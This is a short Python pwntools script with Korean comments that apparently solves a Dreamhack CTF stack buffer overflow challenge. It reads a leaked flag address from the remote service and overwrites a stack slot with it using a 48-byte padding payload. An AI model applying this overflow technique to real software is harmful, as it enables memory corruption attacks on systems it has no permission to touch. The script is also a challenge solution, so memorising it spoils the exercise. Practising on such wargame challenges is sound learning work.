from pwn import *

#p = process('./chall')
p = remote('host8.dreamhack.games', 20955)

# : 이 나올 때 그냥 스킵한다
def skip():
    p.recvuntil(': ')

for _ in range(3): skip()

# 줄바꿈('\n') 전까지의 데이터를 가져온 뒤 마지막 글자를 제외하여 주소 문자열만 추출한다
flag_addr = p.recvuntil('\n')[:-1]
print(flag_addr)

# 추출한 16진수 문자열을 정수로 변환한다
flag_addr = int(flag_addr, 16)
print(flag_addr)
skip()

# 스택 구조상 buf(32) + dummy(8) + real_flag_addr(8) = 총 48바이트를 'A'로 채운다
# 바로 그 뒤에 위치한 fake_flag_addr(rbp-0x10) 자리에 진짜 플래그 주소를 주입한다
payload = b'A' * 48
payload += p64(flag_addr)
p.sendline(payload)

print(p.recv())

p.interactive()
